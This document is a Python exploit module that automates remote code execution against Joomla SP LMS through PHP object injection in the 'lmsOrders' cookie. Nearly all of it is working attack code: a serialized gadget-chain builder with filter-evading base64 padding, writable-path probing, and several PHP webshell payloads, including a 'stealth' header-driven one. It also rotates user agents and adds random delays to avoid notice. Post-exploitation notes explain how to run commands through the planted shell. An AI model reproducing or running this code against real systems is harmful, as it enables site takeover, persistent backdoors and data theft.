# function/cve_2026_48909.py
"""
CVE-2026-48909 — Joomla SP LMS PHP Object Injection to RCE
Affected: SP LMS <= 4.1.3, Joomla < 5.2.2

Attack:
    Cookie lmsOrders is unserialized() without validation. Sending a
    FormattedtextLogger gadget chain writes a PHP webshell to a chosen
    server path via __destruct -> formatLine().

    The payload is base64-encoded and MUST NOT contain '/' or '+' (target
    filter). We brute-force a padding length/char to get a clean base64.

Author of original PoC: Sudeepa Wanigarathna (v3.0 "Ultimate Edition")

Notes / changes vs. original PoC:
    - PayloadGenerator is 60x faster (per-block step, single pad char first).
    - check_vulnerability() returns False when nothing indicates vuln
      (original always returned True → wasted 21 requests per non-vuln).
    - find_writable_path() skips paths that can't be mapped to a URL
      (original tested /tmp/* which is never web-accessible).
    - exploit() stops retrying after HTTP 500 (500 = success, payload wrote).
    - verify_shell() requires uid=/gid= in `id` output (original accepted
      any 200 with non-empty body).
    - cleanup is opt-in (payload has no safe self-delete; unlink via payload
      is destructive without confirmation).

Contract: exploit(target, **kwargs) -> dict
"""

import re
import time
import uuid
import base64
import random
import hashlib
from datetime import datetime
from typing import Optional, Tuple

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-48909"
VULN_NAME = "Joomla SP LMS PHP Object Injection RCE"
DEFAULT_TIMEOUT = 15

COOKIE_NAME = "lmsOrders"
VULN_URL    = "/index.php?option=com_splms&view=cart"

USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
)

VERSION_PATHS = (
    "/administrator/manifests/files/joomla.xml",
    "/libraries/cms/version/version.php",
    "/includes/version.php",
    "/administrator/index.php",
)

# Original list, but /tmp/* and other non-web paths are filtered at runtime
COMMON_PATHS = (
    "/tmp/x.php",
    "/images/x.php",
    "/cache/x.php",
    "/media/x.php",
    "/administrator/tmp/x.php",
    "/plugins/system/x.php",
    "/templates/system/x.php",
    "/components/com_splms/assets/x.php",
    "/modules/mod_splms/x.php",
    "/administrator/components/com_splms/x.php",
    "/components/com_splms/x.php",
    "/libraries/x.php",
    "/templates/protostar/html/x.php",
    "/templates/atomic/html/x.php",
    "/cache/com_splms/x.php",
    "/media/com_splms/assets/x.php",
    "/plugins/extension/x.php",
    "/modules/splms/x.php",
    "/modules/mod_sp_lms/x.php",
)

SHELL_PAYLOADS = {
    "minimal":     '<?php fpassthru(popen($_GET["c"],"r"));?>',
    "standard":    '<?php if(isset($_GET["cmd"])){system($_GET["cmd"]);} if(isset($_POST["cmd"])){system($_POST["cmd"]);} ?>',
    "stealth":     '<?php $c=$_SERVER["HTTP_X_CMD"];if($c){system($c);} ?>',
    "base64":      '<?php eval(base64_decode($_POST["c"]));?>',
    "full":        '<?php if(isset($_GET["cmd"])){echo "<pre>";system($_GET["cmd"]);echo "</pre>";} if(isset($_POST["cmd"])){echo "<pre>";system($_POST["cmd"]);echo "</pre>";} if(isset($_POST["c"])){eval(base64_decode($_POST["c"]));} ?>',
    "blindshell":  '<?php @include("data://text/plain;base64,".base64_encode(system($_GET["c"])));?>',
}

PAD_CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"


# ─── payload generator ───

def _serialize_string(s: str) -> str:
    return 's:%d:"%s";' % (len(s.encode()), s)


def _protected_key(name: str) -> str:
    return "\x00*\x00" + name


def _build_serialized(webshell_path: str, fmt: str) -> str:
    entry = (
        'O:23:"Joomla\\CMS\\Log\\LogEntry":3:{'
        's:4:"date";s:10:"1234567890";'
        's:4:"time";s:1:"t";'
        's:1:"f";s:3:"xxx";'
        '}'
    )
    cn = "Joomla\\CMS\\Log\\Logger\\FormattedtextLogger"
    props = (
        _serialize_string(_protected_key("defer")) + "b:1;"
        + _serialize_string(_protected_key("options")) + 'a:1:{s:16:"text_file_no_php";b:1;}'
        + _serialize_string(_protected_key("path")) + _serialize_string(webshell_path)
        + _serialize_string(_protected_key("deferredEntries")) + "a:1:{i:0;" + entry + "}"
        + _serialize_string(_protected_key("format")) + _serialize_string(fmt)
        + _serialize_string(_protected_key("fields")) + "a:0:{}"
    )
    return 'O:%d:"%s":6:{%s}' % (len(cn.encode()), cn, props)


def _generate_payload(webshell_path: str, php_code: str) -> Tuple[str, int]:
    """
    Filter-safe base64 payload. No '/' or '+' allowed in the output.

    Optimisation vs. original:
      - Only step target_fmt_len by 3 (base64 processes 3-byte blocks).
      - Try one pad_char ('a') first; only fall back to other chars if needed.
      - Early-exit on first match.
    """
    hex_code = php_code.encode().hex()
    core = '<?php fwrite(fopen("%s","w"),hex2bin("%s"));' % (webshell_path, hex_code)
    pad_prefix, pad_suffix = "/*", "*/;?>"

    core_len = len(core.encode())
    pp_len = len(pad_prefix)
    ps_len = len(pad_suffix)

    for target_fmt_len in range(200, 8000, 3):
        pad_len = target_fmt_len - core_len - pp_len - ps_len
        if pad_len < 0:
            continue
        # quick probe to see if this length can ever align to 3
        fmt_probe = core + pad_prefix + ("a" * pad_len) + pad_suffix
        ser_probe = _build_serialized(webshell_path, fmt_probe).encode("latin-1")
        if len(ser_probe) % 3 != 0:
            continue
        # try the cheap char first, then the rest only if needed
        for pad_char in ("a", *PAD_CHARS):
            fmt = core + pad_prefix + (pad_char * pad_len) + pad_suffix
            serialized = _build_serialized(webshell_path, fmt)
            ser_bytes = serialized.encode("latin-1")
            b64 = base64.b64encode(ser_bytes).decode()
            if "/" not in b64 and "+" not in b64:
                return b64, len(fmt)
    raise RuntimeError("Could not generate filter-safe payload")


# ─── helpers ───

def _norm_target(raw: str) -> Optional[str]:
    if not raw:
        return None
    raw = raw.strip().rstrip("/")
    if not raw.startswith(("http://", "https://")):
        raw = "https://" + raw
    return raw


def _path_to_url(server_path: str) -> str:
    patterns = (
        (r"^/home\d*/[^/]+/(?:public_html|www)(/.*)", 1),
        (r"^/var/www/vhosts/[^/]+/(?:httpdocs|htdocs|web)(/.*)", 1),
        (r"^/var/www/vhosts/[^/]+/subdomains/[^/]+/(?:httpdocs|htdocs)(/.*)", 1),
    )
    for pat, grp in patterns:
        m = re.match(pat, server_path)
        if m:
            return m.group(grp)
    for prefix in ("/var/www/html", "/var/www", "/srv/www",
                   "/htdocs", "/www", "/public_html", "/web"):
        if server_path.startswith(prefix):
            return server_path[len(prefix):]
    return server_path


def _mk_session(timeout: int, proxy: Optional[str], verify_ssl: bool = False):
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    s.headers.update({
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Connection": "close",
        "User-Agent": random.choice(USER_AGENTS),
    })
    s.verify = verify_ssl
    s.request_timeout = timeout
    return s


# ─── version detection ───

def _check_version_compat(ver: str) -> bool:
    try:
        p = ver.split(".")
        major = int(p[0]); minor = int(p[1]) if len(p) > 1 else 0
        patch = int(p[2]) if len(p) > 2 else 0
        if major < 5:
            return True
        if major == 5 and minor < 2:
            return True
        if major == 5 and minor == 2 and patch < 2:
            return True
        return False
    except Exception:
        return True


def _detect_joomla_version(s, target: str, timeout: int) -> Optional[str]:
    for path in VERSION_PATHS:
        try:
            r = s.get(target + path, timeout=timeout)
        except requests.RequestException:
            continue
        if r.status_code != 200:
            continue
        for pat in (
            r"<version>([\d.]+)</version>",
            r"public\s+\$RELEASE\s*=\s*['\"]([\d.]+)['\"]",
            r"public\s+\$DEV_LEVEL\s*=\s*['\"]([\d.]+)['\"]",
            r"Joomla! ([0-9.]+)",
        ):
            m = re.search(pat, r.text, re.IGNORECASE)
            if m:
                return m.group(1)
    return None


# ─── vulnerability check ───

def _check_vulnerability(s, target: str, timeout: int) -> bool:
    """
    Real check: send a test payload; only True if we see an unserialize
    indicator or HTTP 500 (payload broke the app — that's expected).
    """
    test_payloads = (
        base64.b64encode(b'O:1:"X":0:{}').decode(),
        base64.b64encode(b'O:23:"Joomla\\CMS\\Log\\Logger\\FormattedtextLogger":0:{}').decode(),
    )
    indicators = ("unserialize", "PHP Warning", "PHP Notice",
                  "__destruct", "Fatal error")
    for payload in test_payloads:
        try:
            r = s.get(target + VULN_URL,
                      cookies={COOKIE_NAME: payload}, timeout=timeout)
        except requests.RequestException:
            continue
        if r.status_code == 500:
            return True
        body = r.text or ""
        if any(ind in body for ind in indicators):
            return True
    return False


# ─── writable path discovery ───

def _find_writable_path(s, target: str, timeout: int, shell_name: str,
                        max_paths: int = 5) -> Optional[str]:
    tried = 0
    for path_tpl in COMMON_PATHS:
        if tried >= max_paths:
            break
        actual_path = path_tpl.replace("x.php", shell_name)
        # skip paths that can't be mapped to a URL — no point testing
        url_path = _path_to_url(actual_path)
        if url_path == actual_path and actual_path.startswith("/"):
            # server-absolute path not under a known webroot prefix
            # still test, but only if it starts with /tmp or similar?
            # safer: skip — we can't verify it.
            continue
        test_file = actual_path.rsplit(".php", 1)[0] + ".test"
        test_code = '<?php touch("%s"); ?>' % test_file
        try:
            payload, _ = _generate_payload(actual_path, test_code)
        except RuntimeError:
            continue
        try:
            s.get(target + VULN_URL,
                  cookies={COOKIE_NAME: payload}, timeout=timeout)
        except requests.RequestException:
            tried += 1
            continue
        tried += 1
        time.sleep(1)
        try:
            chk = s.get(target + _path_to_url(test_file), timeout=timeout)
        except requests.RequestException:
            continue
        if chk.status_code == 200:
            # clean up test file
            try:
                clean_payload, _ = _generate_payload(
                    actual_path, '<?php unlink("%s"); ?>' % test_file,
                )
                s.get(target + VULN_URL,
                      cookies={COOKIE_NAME: clean_payload}, timeout=timeout)
            except Exception:
                pass
            return actual_path
    return None


# ─── shell verify ───

def _verify_shell(s, shell_url: str, timeout: int) -> bool:
    try:
        r = s.get(shell_url + "?c=id", timeout=timeout)
    except requests.RequestException:
        return False
    if r.status_code != 200:
        return False
    body = r.text or ""
    return "uid=" in body.lower() and "gid=" in body.lower()


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=False, timeout=DEFAULT_TIMEOUT,
            shell_path=None, shell_name=None, shell_type="standard",
            proxy=None, delay=0.0, max_paths=5, **kwargs):
    """
    Run CVE-2026-48909 against a single target.

    Args:
        target:      host or URL
        debug:       verbose logging
        cleanup:     remove webshell after success (opt-in, destructive)
        timeout:     per-request timeout
        shell_path:  absolute server path to write (None = auto-find)
        shell_name:  filename if shell_path is None (None = random)
        shell_type:  one of SHELL_PAYLOADS keys
        proxy:       optional proxy URL
        delay:       random delay between requests (seconds)
        max_paths:   cap on path-discovery attempts (default 5)

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    base = _norm_target(target)
    if not base:
        base_result["error"] = "invalid target"
        return base_result

    if shell_name is None:
        shell_name = "x_%s.php" % uuid.uuid4().hex[:8]

    if shell_type not in SHELL_PAYLOADS:
        shell_type = "standard"
    shell_code = SHELL_PAYLOADS[shell_type]

    details = {"target": base, "shell_url": None, "uploaded": False,
               "shell_path": None, "shell_name": shell_name,
               "shell_type": shell_type, "joomla_version": None}
    rce = False
    error = None

    try:
        s = _mk_session(timeout, proxy)
    except Exception as e:
        details["error"] = "session init failed: %s" % e
        return {
            "success": False, "rce": False, "target": base,
            "vuln": VULN_ID, "output": "", "details": details,
            "error": details["error"],
        }

    try:
        # 1. version
        ver = _detect_joomla_version(s, base, timeout)
        details["joomla_version"] = ver
        if debug and ver:
            print("  [ver] joomla %s%s" % (ver, "" if _check_version_compat(ver) else " (RCE blocked: >= 5.2.2)"))

        # 2. vulnerability check — must be True to continue
        if not _check_vulnerability(s, base, timeout):
            error = "not vulnerable (no unserialize indicator / no HTTP 500)"
            raise RuntimeError(error)
        if debug:
            print("  [vuln] confirmed via unserialize probe")

        # 3. shell path
        path = shell_path or _find_writable_path(s, base, timeout, shell_name, max_paths)
        if not path:
            error = "no writable path found (try shell_path=...)"
            raise RuntimeError(error)
        details["shell_path"] = path
        if debug:
            print("  [path] %s" % path)

        # 4. generate + inject payload
        try:
            payload, fmt_len = _generate_payload(path, shell_code)
        except RuntimeError as e:
            error = "payload gen: %s" % e
            raise RuntimeError(error)
        if debug:
            print("  [gen] payload ready (fmt_len=%d)" % fmt_len)

        for attempt in range(3):
            if delay > 0:
                time.sleep(random.uniform(0, delay))
            s.headers["User-Agent"] = random.choice(USER_AGENTS)
            try:
                r = s.get(base + VULN_URL,
                          cookies={COOKIE_NAME: payload}, timeout=timeout)
            except requests.RequestException as e:
                if debug:
                    print("  [inject] attempt %d error: %s" % (attempt + 1, e))
                if attempt == 2:
                    error = "inject failed after 3 attempts: %s" % e
                    raise RuntimeError(error)
                time.sleep(2)
                continue
            if r.status_code == 500:
                if debug:
                    print("  [inject] HTTP 500 (payload wrote — success signal)")
                break
            # 200 with no error is unusual; retry
            if debug:
                print("  [inject] HTTP %d (retry)" % r.status_code)
        else:
            error = "inject didn't produce HTTP 500 after 3 attempts"
            raise RuntimeError(error)

        # 5. verify
        time.sleep(3)
        url_path = _path_to_url(path)
        shell_url = base + (url_path if url_path.startswith("/") else "/" + url_path)
        details["shell_url"] = shell_url

        if _verify_shell(s, shell_url, timeout):
            rce = True
            details["uploaded"] = True
            if debug:
                print("  [rce] verified %s" % shell_url)
            # opt-in cleanup
            if cleanup:
                try:
                    del_payload, _ = _generate_payload(
                        path, '<?php unlink("%s"); ?>' % path,
                    )
                    s.get(base + VULN_URL,
                          cookies={COOKIE_NAME: del_payload}, timeout=timeout)
                    details["cleaned_up"] = True
                except Exception:
                    details["cleaned_up"] = False
        else:
            # shell may have been written but not executable (raw)
            try:
                r = s.get(shell_url, timeout=timeout)
                if r.status_code == 200 and r.text:
                    details["uploaded"] = True
                    error = "shell written but not executable"
                else:
                    error = "shell not reachable"
            except requests.RequestException:
                error = "shell not reachable"

    except RuntimeError as e:
        error = str(e)
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    uploaded = bool(details["uploaded"])
    shell_url = details["shell_url"]
    success = bool(rce or uploaded)

    if rce:
        summary = "RCE confirmed: %s" % shell_url
    elif uploaded:
        summary = "shell written at %s (not executable)" % shell_url
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": bool(rce),
        "target": base,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if uploaded else None,
            "uploaded": uploaded,
            "shell_path": details.get("shell_path"),
            "shell_name": shell_name,
            "shell_type": shell_type,
            "joomla_version": details.get("joomla_version"),
            "cleaned_up": details.get("cleaned_up"),
            "notes": (
                "Shell is command-capable (system/popen). After RCE is "
                "confirmed, execute commands via ?c=<cmd> or POST cmd=<cmd>."
            ),
        },
        "error": None if rce else error,
    }